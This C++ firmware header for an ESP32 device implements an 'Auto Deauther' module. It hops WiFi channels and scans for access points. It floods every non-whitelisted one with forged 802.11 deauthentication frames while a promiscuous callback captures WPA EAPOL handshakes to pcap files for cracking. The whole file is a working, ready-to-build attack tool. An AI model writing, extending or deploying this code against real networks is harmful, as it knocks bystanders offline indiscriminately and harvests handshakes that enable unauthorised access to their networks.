#pragma once
// Auto Deauther - FAITHFUL port of V1 autoDeauther() + eapolSnifferAutoCallback().
// Pixel-exact dashboard (NAVY top bar + "AUTO DEAUTH", CH SCAN/HIT badge, 1-13
// channel bar, counter card "APs hit" + pkts/EAPOL/WLskip/cyc/seen, last-target
// line, recent[5] list, footer "DEL=stop  auto hop 1-13  deauth x5/AP"), the V1
// deauth frame (reason 0x07, 10x TX per call, 5 calls/AP), 15s MAC-history dedup,
// Karma whitelist from /evil/config/config.txt, and concurrent EAPOL sniff with
// handshake capture to /evil/handshakes/HS_<ap>.pcap via Storage.
//
// Faithful-rebuild notes:
//  - V1 rendered into a single M5Canvas sprite (zero flicker). The device-
//    agnostic Display facade exposes no offscreen buffer, so render() draws
//    direct; it is throttled + only called on change. A buffered Display facade
//    (offscreen canvas on the board side) is the proper zero-flicker fix and is
//    the one piece of this screen not yet pixel-for-pixel. Layout/coords/colors
//    are identical.
//  - V1's captureAssociatedBeacon() did a blocking 13-channel re-scan INSIDE the
//    promiscuous RX callback and drew with M5.Lcd directly: unsafe on IDF5 and
//    not device-agnostic. Omitted; the EAPOL capture itself is preserved.
//  - V1 blocked in a while-loop polling keys; here it is a cooperative state
//    machine over loop() with an async scan, so BACK/DEL stay responsive.
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_task_wdt.h>
#include "../../core/sd_card.h"
#include <string.h>
#include <ctype.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared)
#include "../../core/layout.h"     // responsive lay::px / lay::body / lay::scale
#include "../../core/wifi_bands.h" // dual-band hop (scan + deauth 5GHz APs on the C5 Mini)

namespace evil {
namespace autodeauth_detail {

// ---- EAPOL capture state shared with the promiscuous RX callback ----
struct __attribute__((packed)) PcapHdr {
  uint32_t magic = 0xa1b2c3d4; uint16_t vmaj = 2, vmin = 4;
  int32_t thiszone = 0; uint32_t sigfigs = 0, snaplen = 65535, network = 105;
};
struct __attribute__((packed)) PcapRec { uint32_t ts_sec, ts_usec, incl_len, orig_len; };

static volatile int      g_eapol = 0;        // nombreDeEAPOLAuto
static uint8_t           g_lastEapolBssid[6] = {0};
static volatile bool     g_eapolDetected = false;

// V1 mac_history: 512 slots, cleared every 15s. Shared by the cb (EAPOL seen)
// and the main loop (deauth dedup). Same benign race as V1.
// Heap-allocated in enter() and freed in exit() (was 3K of permanent .bss);
// every accessor bails while it is null.
static constexpr int MAC_HIST = 512;
static uint8_t  (*g_macHist)[6] = nullptr;
static int      g_macCursor = 0;
static bool     g_macInit = false;

inline void macClear() {
  if (!g_macHist) return;
  memset(g_macHist, 0, MAC_HIST * 6);
  g_macCursor = 0; g_macInit = true;
  Serial.println(F("MAC history cleared."));   // V1 clear_mac_history trace
}
inline void macSave(const uint8_t* m) {
  if (!g_macHist) return;
  if (!g_macInit) macClear();
  int idx = g_macCursor;                       // snapshot: bound the index we actually write
  if (idx < 0 || idx >= MAC_HIST) idx = 0;     // never let the race reach g_macHist[512]
  memcpy(g_macHist[idx], m, 6);
  g_macCursor = idx + 1;
}
inline bool macSeen(const uint8_t* m) {
  // V1 seen_mac: linear scan, true on any match. Real BSSIDs are never all-zero,
  // so empty (zeroed) slots never match a real query.
  if (!g_macInit || !g_macHist) return false;
  for (int i = 0; i < MAC_HIST; ++i) if (memcmp(g_macHist[i], m, 6) == 0) return true;
  return false;
}

// V1 estUnPaquetEAPOL (LLC/SNAP 88-8E, with QoS +2 shift).
static bool isEapol(const wifi_promiscuous_pkt_t* p) {
  const uint8_t* d = p->payload; int len = p->rx_ctrl.sig_len;
  if (len < 24 + 8 + 4) return false;
  if (d[24]==0xAA&&d[25]==0xAA&&d[26]==0x03&&d[27]==0x00&&d[28]==0x00&&d[29]==0x00&&d[30]==0x88&&d[31]==0x8E) return true;
  if ((d[0]&0x0F)==0x08 && d[26]==0xAA&&d[27]==0xAA&&d[28]==0x03&&d[29]==0x00&&d[30]==0x00&&d[31]==0x00&&d[32]==0x88&&d[33]==0x8E) return true;
  return false;
}
// V1 isBeacon (type 0 subtype 8).
static bool isBeacon(const wifi_promiscuous_pkt_t* p) {
  if (p->rx_ctrl.sig_len < 24) return false;
  uint16_t fc = ((uint16_t)p->payload[1] << 8) | p->payload[0];
  return (((fc & 0x000C) >> 2) == 0) && (((fc & 0x00F0) >> 4) == 8);
}
// V1 extractBSSID.
static void extractBssid(const uint8_t* pl, uint16_t fc, uint8_t* out) {
  uint8_t type = (fc & 0x000C) >> 2, toDS = (fc & 0x0100) >> 8, fromDS = (fc & 0x0200) >> 9;
  if (type == 0) memcpy(out, &pl[16], 6);
  else if (type == 2) {
    if (!toDS && !fromDS) memcpy(out, &pl[16], 6);
    else if (toDS && !fromDS) memcpy(out, &pl[4], 6);
    else if (!toDS && fromDS) memcpy(out, &pl[10], 6);
    else memset(out, 0, 6);
  } else memset(out, 0, 6);
}

// SPSC ring (same fix as deauther.h #23): the promiscuous RX callback runs in
// the WiFi task and must NOT write the SD. The old savePcap() did blocking
// evilFS().open/write + vTaskDelay(10) straight from the callback, which stalls the
// driver and the handshakes never land. The callback now only counts + copies
// the frame here; drainRing() (app task, loop()) writes the pcap off the queue.
static constexpr uint8_t  CAPQ    = 8;
static constexpr uint16_t CAP_BUF = sizeof(wifi_pkt_rx_ctrl_t) + 400;
struct Cap { uint16_t total; uint8_t kind; uint8_t raw[CAP_BUF]; };  // kind 0=eapol 1=beacon
static Cap*             g_capQ    = nullptr;
static volatile uint8_t g_head    = 0, g_tail = 0;
static uint32_t         g_dropped = 0;

static void enqueue(const wifi_promiscuous_pkt_t* p, uint16_t len, uint8_t kind) {
  if (!g_capQ) return;
  uint8_t next = (g_head + 1) % CAPQ;
  if (next == g_tail) { g_dropped++; return; }
  Cap& c = g_capQ[g_head];
  uint16_t total = sizeof(wifi_pkt_rx_ctrl_t) + len;
  if (total > CAP_BUF) total = CAP_BUF;
  memcpy(c.raw, p, total);
  // memcpy clamps the stored payload to CAP_BUF; pin sig_len to what we actually stored so the pcap
  // writer never reads past c.raw (ordinary beacons exceed the buffer).
  uint16_t stored = total - (uint16_t)sizeof(wifi_pkt_rx_ctrl_t);
  if (kind == 1 && stored >= 4) stored -= 4;  // beacon: drop FCS (V1)
  ((wifi_promiscuous_pkt_t*)c.raw)->rx_ctrl.sig_len = stored;
  c.total = total; c.kind = kind;
  g_head = next;
}

// App-task pcap writer (drained from loop(), NEVER the WiFi callback). Uses the
// Storage facade (serialised SD) like hs_deauth_sniff.h, not raw SD from the cb.
static void writePcap(const wifi_promiscuous_pkt_t* pk) {
  evilWdtFeed();
  const uint8_t* a1 = pk->payload + 4;
  const uint8_t* a2 = pk->payload + 10;
  const uint8_t* bssid = pk->payload + 16;
  const uint8_t* ap = (memcmp(a1, bssid, 6) == 0) ? a1 : a2;
  char path[52];
  snprintf(path, sizeof(path), "/evil/handshakes/HS_%02X%02X%02X%02X%02X%02X.pcap",
           ap[0], ap[1], ap[2], ap[3], ap[4], ap[5]);
  bool existed = storage().exists(path);
  fs::File f = storage().open(path, existed ? "a" : "w", true);
  if (!f) return;
  if (!existed) { PcapHdr h; f.write((const uint8_t*)&h, sizeof(h)); }
  PcapRec r;                                        // V1: hardware us clock
  r.ts_sec  = pk->rx_ctrl.timestamp / 1000000;
  r.ts_usec = pk->rx_ctrl.timestamp % 1000000;
  r.incl_len = r.orig_len = pk->rx_ctrl.sig_len;
  f.write((const uint8_t*)&r, sizeof(r));
  f.write(pk->payload, pk->rx_ctrl.sig_len);
  f.close();
}

static void drainRing() {
  if (!g_capQ) return;
  while (g_tail != g_head) {
    writePcap((wifi_promiscuous_pkt_t*)g_capQ[g_tail].raw);
    g_tail = (g_tail + 1) % CAPQ;
  }
}

// V1 eapolSnifferAutoCallback.
static void rxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  auto* p = (wifi_promiscuous_pkt_t*)buf;
  uint16_t fc = ((uint16_t)p->payload[1] << 8) | p->payload[0];
  uint8_t bssid[6]; extractBssid(p->payload, fc, bssid);
  uint16_t len = p->rx_ctrl.sig_len;
  if (isEapol(p)) {
    Serial.println(F("EAPOL Detected!"));        // V1 trace
    enqueue(p, len, 0);                           // defer SD write to the app task
    g_eapol++;
    memcpy(g_lastEapolBssid, bssid, 6);
    g_eapolDetected = true;
    if (!macSeen(bssid)) macSave(bssid);
  } else if (g_eapolDetected && isBeacon(p)) {
    if (memcmp(g_lastEapolBssid, bssid, 6) == 0) {
      Serial.println(F("Associated beacon detected !"));   // V1 trace
      enqueue(p, len, 1);                         // FCS trimmed in enqueue, written off-task
      g_eapolDetected = false;
    }
  }
}

// V1 sendDeauthPacketAuto: reason 0x07, set channel, 10x TX with delay(1).
static uint8_t g_deauth[26] = {
    0xC0, 0x00, 0x3A, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x07, 0x00};
static void sendDeauth(const uint8_t* apMac, uint8_t channel) {
  memcpy(&g_deauth[10], apMac, 6);
  memcpy(&g_deauth[16], apMac, 6);
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  for (int i = 0; i < 10; ++i) { esp_wifi_80211_tx(WIFI_IF_STA, g_deauth, 26, false); delay(1); }
  Serial.println(F("Deauth packets sent"));      // V1 sendDeauthPacketAuto trace
  Serial.println(F("==============================="));
}

}  // namespace autodeauth_detail

class AutoDeautherModule : public Module {
 public:
  const char* name() const override { return "Auto Deauther"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 44; }

  bool enter(Context& ctx) override {
    ctx.display.beginBuffer(8);   // flicker-free live redraw (off-screen canvas)
    namespace A = autodeauth_detail;
    A::g_macHist = (uint8_t (*)[6])calloc(A::MAC_HIST, 6);
    if (!A::g_macHist) { ctx.display.endBuffer(); return false; }
    radio().acquire(Radio::WIFI);
    WiFi.disconnect();
    loadWhitelist();
    // V1: nombreDeEAPOLAuto is a boot-lifetime global, NEVER reset inside
    // autoDeauther() -> the "EAPOL n" figure is cumulative across sessions.
    A::g_eapolDetected = false; A::g_macInit = false; A::macClear();
    A::g_head = A::g_tail = 0; A::g_dropped = 0;
    if (!A::g_capQ) A::g_capQ = (A::Cap*)malloc(sizeof(A::Cap) * A::CAPQ);   // deferred-write ring
    evilFS().mkdir("/evil"); evilFS().mkdir("/evil/handshakes");
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(A::rxCb);
    bands::ensureDualBand();   // C5 Mini: the per-channel scan + deauth below then also cover 5GHz
    channel_ = 1; esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
    apsHit_ = pktsSent_ = wlSkipped_ = cycles_ = 0; lastFound_ = 0;
    haveLt_ = false; recentN_ = 0; scanning_ = false;
    st_ = IDLE; lastTick_ = 0; lastClear_ = millis(); lastRender_ = 0;
    render(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    namespace A = autodeauth_detail;
    if (ctx.nav == Nav::BACK || ctx.key == '\b' || ctx.key == '`') return Tick::DONE;  // V1 stop: BACKSPACE + '`'
    // #24: user-settable per-channel EAPOL sniff window (0.5s steps). LEFT/RIGHT where the
    // device has them, plus UP/DOWN so the 2-button StickS3 (no LEFT/RIGHT) can tune it too.
    // DOWN wraps 500->10000 so StickS3 (no UP) still reaches the whole range.
    if (ctx.nav == Nav::LEFT  || ctx.nav == Nav::DOWN) { listenMs_ = (listenMs_ <= 500) ? 10000 : listenMs_ - 500; render(ctx); }
    if (ctx.nav == Nav::RIGHT || ctx.nav == Nav::UP)   { if (listenMs_ < 10000) listenMs_ += 500; render(ctx); }
    A::drainRing();   // #23-class fix: write captured handshakes from the app task
    uint32_t now = millis();
    if (now - lastClear_ > 15000) { A::macClear(); lastClear_ = now; }

    switch (st_) {
      case IDLE:
        if (now - lastTick_ > 200) {
          scanning_ = true; render(ctx);
          esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
          WiFi.scanNetworks(true /*async*/, true /*hidden*/, false, 300, channel_);
          st_ = SCAN_WAIT;
        }
        break;
      case SCAN_WAIT: {
        int n = WiFi.scanComplete();
        if (n == WIFI_SCAN_RUNNING) break;
        scanning_ = false;
        lastFound_ = (n > 0) ? n : 0;
        scanN_ = lastFound_; scanIdx_ = 0; hitsBefore_ = apsHit_;
        // promiscuous can be dropped by the scan; re-assert for the EAPOL window
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb(A::rxCb);
        st_ = (scanN_ > 0) ? DEAUTH : nextChannel();
        render(ctx);
        break;
      }
      case DEAUTH: {
        if (scanIdx_ >= scanN_) {
          if (apsHit_ > hitsBefore_) { listenStart_ = now; st_ = LISTEN; }
          else { st_ = nextChannel(); }
          break;
        }
        processAp(scanIdx_++);     // one AP per frame keeps input responsive
        render(ctx);
        break;
      }
      case LISTEN:
        if (now - listenStart_ >= listenMs_) { WiFi.scanDelete(); st_ = nextChannel(); }  // #24: configurable
        else if (now - lastRender_ > 80) render(ctx);
        break;
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    ctx.display.endBuffer();
    (void)ctx;
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(false);
    delay(10);   // let an in-flight rx callback finish before freeing
    { namespace A = autodeauth_detail;
      A::drainRing();   // flush frames still queued
      A::g_macInit = false; free(A::g_macHist); A::g_macHist = nullptr;
      if (A::g_capQ) { free(A::g_capQ); A::g_capQ = nullptr; } }
    WiFi.scanDelete();
    WiFi.disconnect(true, false);
    radio().release();
  }

 private:
  enum State { IDLE, SCAN_WAIT, DEAUTH, LISTEN };

  // V1 colours (exact RGB565), not the generic palette (GRY/ORG/CARD/DIM differ).
  // V1 palette: BG/NAVY/GRN/WHT come from the theme (menuBackgroundColor / selected / focus /
  // unfocused) -> read from theme() at use; the rest are V1 literals.
  static constexpr Color RED=0xF800, ORG=0xFDA0, CYN=0x07FF, GRY=0x7BEF,
                         YEL=0xFFE0, CARD=0x1906, DIM=0x4208;
  Color rssiCol(int r) { return r >= -60 ? theme().menuTextFocus : (r >= -72 ? YEL : (r >= -82 ? ORG : RED)); }

  State nextChannel() {
    channel_ = bands::next(channel_);                       // 2.4 1-13 then 5GHz on the C5 Mini (EVIL_DUALBAND); 2.4-only elsewhere
    if (channel_ == bands::kHop[0]) cycles_++;              // wrapped back to the first channel = one full sweep
    lastTick_ = millis();
    return IDLE;
  }

  void processAp(int i) {
    namespace A = autodeauth_detail;
    uint8_t* b = WiFi.BSSID(i);
    if (!b) return;
    if (A::macSeen(b)) return;
    String ap = WiFi.SSID(i);
    if (isWhitelisted(ap)) {
      bool fresh = true;
      for (int k = 0; k < wlSeenN_ && k < kWlSeen; ++k) if (wlSeen_[k] == ap) { fresh = false; break; }
      if (fresh) { if (wlSeenN_ < kWlSeen) wlSeen_[wlSeenN_++] = ap; wlSkipped_++; }
      return;
    }
    int32_t rssi = WiFi.RSSI(i), ch = WiFi.channel(i);
    char secTmp[20]; secStr(WiFi.encryptionType(i), secTmp, sizeof secTmp);   // V1 per-AP serial trace
    Serial.printf("[AutoDeauth] %s %s %s %ddBm ch%d\n", ap.c_str(), WiFi.BSSIDstr(i).c_str(), secTmp, (int)rssi, (int)ch);
    A::macSave(b);
    for (int k = 0; k < 5; ++k) { A::sendDeauth(b, (uint8_t)ch); pktsSent_++; }
    apsHit_++;
    strncpy(ltSsid_, ap.c_str(), sizeof ltSsid_ - 1); ltSsid_[sizeof ltSsid_ - 1] = 0;
    strncpy(ltBssid_, WiFi.BSSIDstr(i).c_str(), sizeof ltBssid_ - 1); ltBssid_[sizeof ltBssid_ - 1] = 0;
    secStr(WiFi.encryptionType(i), ltSec_, sizeof ltSec_);
    ltRssi_ = rssi; ltCh_ = ch; haveLt_ = true;
    pushRecent(ltSsid_, ltCh_, ltRssi_);
  }

  void pushRecent(const char* s, int c, int r) {
    for (int i = (recentN_ < 5 ? recentN_ : 4); i > 0; --i) recent_[i] = recent_[i - 1];
    strncpy(recent_[0].ssid, s, sizeof recent_[0].ssid - 1); recent_[0].ssid[sizeof recent_[0].ssid - 1] = 0;
    recent_[0].rssi = (int8_t)r; recent_[0].ch = (uint8_t)c;
    if (recentN_ < 5) recentN_++;
  }

  static void secStr(int enc, char* out, size_t n) {   // V1 security_int_to_string (exact wording)
    const char* s;
    switch (enc) {
      case WIFI_AUTH_OPEN: s = "OPEN"; break;
      case WIFI_AUTH_WEP: s = "WEP"; break;
      case WIFI_AUTH_WPA_PSK: s = "WPA_PSK"; break;
      case WIFI_AUTH_WPA2_PSK: s = "WPA2_PSK"; break;
      case WIFI_AUTH_WPA_WPA2_PSK: s = "WPA/WPA2_PSK"; break;
      case WIFI_AUTH_WPA2_ENTERPRISE: s = "WPA2_ENTERPRISE"; break;
      case WIFI_AUTH_WPA3_PSK: s = "WPA3_PSK"; break;
      default: s = "UNKNOWN"; break;
    }
    // V1 copies into a 12-byte ltSec buffer (strncpy, same truncation as here).
    strncpy(out, s, n - 1); out[n - 1] = 0;
  }

  // ---- Karma whitelist (V1 KarmaAutoWhitelist=a,b,pre*) from Storage ----
  void loadWhitelist() {
    wlN_ = 0; wlSeenN_ = 0;
    storage().forEachLine("/evil/config/config.txt", [&](const String& line) {
      int eq = line.indexOf('=');
      if (eq < 0) return true;
      String key = line.substring(0, eq); key.trim();
      if (key != "KarmaAutoWhitelist") return true;
      String v = line.substring(eq + 1);
      int start = 0;
      while (start < (int)v.length() && wlN_ < kWl) {
        int comma = v.indexOf(',', start);
        String tok = (comma < 0) ? v.substring(start) : v.substring(start, comma);
        // V1 readConfigFile does NOT trim tokens: space-padded entries are kept
        // verbatim and matched as-is (e.g. " home " stays whitelisted).
        if (tok.length()) wl_[wlN_++] = tok;
        if (comma < 0) break; start = comma + 1;
      }
      return false;
    });
  }
  // V1 wildcardMatchCI: case-insensitive full glob ('*' matches anywhere, any
  // number of stars, mid-pattern stars). Faithful port of ino L10984-11010.
  static bool wildcardMatchCI(const char* pattern, const char* str) {
    const char* p = pattern;
    const char* s = str;
    const char* star = nullptr;
    const char* ss = nullptr;
    while (*s) {
      if (*p == '*') { star = p++; ss = s; continue; }
      if (*p && (tolower((unsigned char)*p) == tolower((unsigned char)*s))) { ++p; ++s; continue; }
      if (star) { p = star + 1; s = ++ss; continue; }
      return false;
    }
    while (*p == '*') ++p;
    return *p == '\0';
  }
  bool isWhitelisted(const String& ssid) {   // V1 isSSIDWhitelisted
    for (int i = 0; i < wlN_; ++i)
      if (wildcardMatchCI(wl_[i].c_str(), ssid.c_str())) return true;
    return false;
  }

  // ---------- faithful dashboard (V1 render lambda) ----------
  void render(Context& ctx) {
    namespace A = autodeauth_detail;
    lastRender_ = millis();
    Display& d = ctx.display;
    const int W = d.width(), H = d.height();
    char t[40];
    const Color BG=theme().menuBg, NAVY=theme().menuSelBg, GRN=theme().menuTextFocus, WHT=theme().menuTextUnfoc;  // V1 theme vars

    d.clear(BG);
    d.fillRect(0, 0, W, lay::px(d, 14), NAVY);
    d.setText(RED, NAVY, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 4), "AUTO DEAUTH");
    { char cm[18]; snprintf(cm, sizeof cm, "CH%d %s", channel_, scanning_ ? "SCAN" : "HIT");
      int pw = (int)strlen(cm) * lay::px(d, 6) + lay::px(d, 8); Color pc = scanning_ ? CYN : ORG;
      d.fillRoundRect(W - pw - lay::px(d, 2), lay::px(d, 2), pw, lay::px(d, 11), lay::px(d, 3), pc);
      d.setText(BG, pc, lay::body(d)); d.text(W - pw + lay::px(d, 2), lay::px(d, 4), cm); }

    int cw = (W - lay::px(d, 8)) / 13;
    for (int c = 1; c <= 13; ++c)
      d.fillRect(lay::px(d, 4) + (c - 1) * cw, lay::px(d, 16), cw - lay::px(d, 1), lay::px(d, 4), (c == channel_) ? (scanning_ ? CYN : ORG) : DIM);

    d.fillRoundRect(lay::px(d, 3), lay::px(d, 23), lay::px(d, 52), lay::px(d, 30), lay::px(d, 4), CARD);
    snprintf(t, sizeof t, "%lu", (unsigned long)apsHit_);
    d.setText(RED, CARD, (W < 240) ? 2.0f * lay::scale(d) : lay::big(d)); d.text(lay::px(d, 8), lay::px(d, 27), t);   // Mini: lay::big is 1x -> card number too small
    d.setText(GRY, CARD, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 45), "APs hit");

    snprintf(t, sizeof t, "pkts %lu", (unsigned long)pktsSent_); d.setText(CYN, BG, lay::body(d)); d.text(lay::px(d, 60), lay::px(d, 25), t);
    snprintf(t, sizeof t, "EAPOL %d", A::g_eapol);               d.setText(GRN, BG, lay::body(d)); d.text(lay::px(d, 60), lay::px(d, 36), t);
    snprintf(t, sizeof t, "WLskip %lu", (unsigned long)wlSkipped_); d.setText(wlSkipped_ ? YEL : GRY, BG, lay::body(d)); d.text(lay::px(d, 60), lay::px(d, 47), t);
    snprintf(t, sizeof t, "cyc %lu", (unsigned long)cycles_);    d.setText(GRY, BG, lay::body(d)); d.text(lay::rx(d, 150), lay::px(d, 25), t);
    snprintf(t, sizeof t, "seen %d", lastFound_);                d.setText(GRY, BG, lay::body(d)); d.text(lay::rx(d, 150), lay::px(d, 36), t);

    d.drawFastHLine(0, lay::px(d, 56), W, NAVY);
    if (haveLt_) {
      snprintf(t, sizeof t, "%.*s", lay::fit(22, d.width() / 6), ltSsid_[0] ? ltSsid_ : "(hidden)");
      d.setText(rssiCol(ltRssi_), BG, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 60), t);
      snprintf(t, sizeof t, "%s c%d %ddBm %s", ltBssid_, ltCh_, ltRssi_, ltSec_);
      d.setText(WHT, BG, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 72), t);
    } else {
      d.setText(GRY, BG, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 64), "scanning for targets...");
    }
    d.setText(ORG, BG, lay::body(d)); d.text(lay::px(d, 4), lay::px(d, 86), "recent:");
    int yy = lay::px(d, 97);
    for (int i = 0; i < recentN_ && yy < H - lay::px(d, 12); ++i) {
      snprintf(t, sizeof t, "%-16.16s c%d %ddBm", recent_[i].ssid[0] ? recent_[i].ssid : "(hidden)", recent_[i].ch, recent_[i].rssi);
      d.setText(rssiCol(recent_[i].rssi), BG, lay::body(d)); d.text(lay::px(d, 4), yy, t); yy += lay::px(d, 10);
    }
    d.fillRect(0, H - lay::px(d, 11), W, lay::px(d, 11), NAVY);
    { char f[48]; snprintf(f, sizeof f, "DEL=stop  <>sniff %lums  x5/AP", (unsigned long)listenMs_);
      d.setText(GRY, NAVY, lay::body(d)); d.text(lay::px(d, 3), H - lay::px(d, 9), f); }
    d.flush();
  }

  // state
  State    st_ = IDLE;
  int      channel_ = 1;
  bool     scanning_ = false;
  uint32_t lastTick_ = 0, lastClear_ = 0, lastRender_ = 0, listenStart_ = 0;
  uint32_t listenMs_ = 2000;   // #24: per-channel EAPOL sniff window (default = V1's 2s)
  int      scanN_ = 0, scanIdx_ = 0, lastFound_ = 0;
  uint32_t apsHit_ = 0, pktsSent_ = 0, wlSkipped_ = 0, cycles_ = 0, hitsBefore_ = 0;

  // last target
  bool    haveLt_ = false;
  char    ltSsid_[28] = "", ltBssid_[18] = "", ltSec_[12] = "";
  int     ltRssi_ = 0, ltCh_ = 0;

  // recent[5]
  struct AdRec { char ssid[22]; int8_t rssi; uint8_t ch; };
  AdRec   recent_[5];
  int     recentN_ = 0;

  // whitelist
  static constexpr int kWl = 24, kWlSeen = 24;
  String  wl_[kWl]; int wlN_ = 0;
  String  wlSeen_[kWlSeen]; int wlSeenN_ = 0;
};

}  // namespace evil
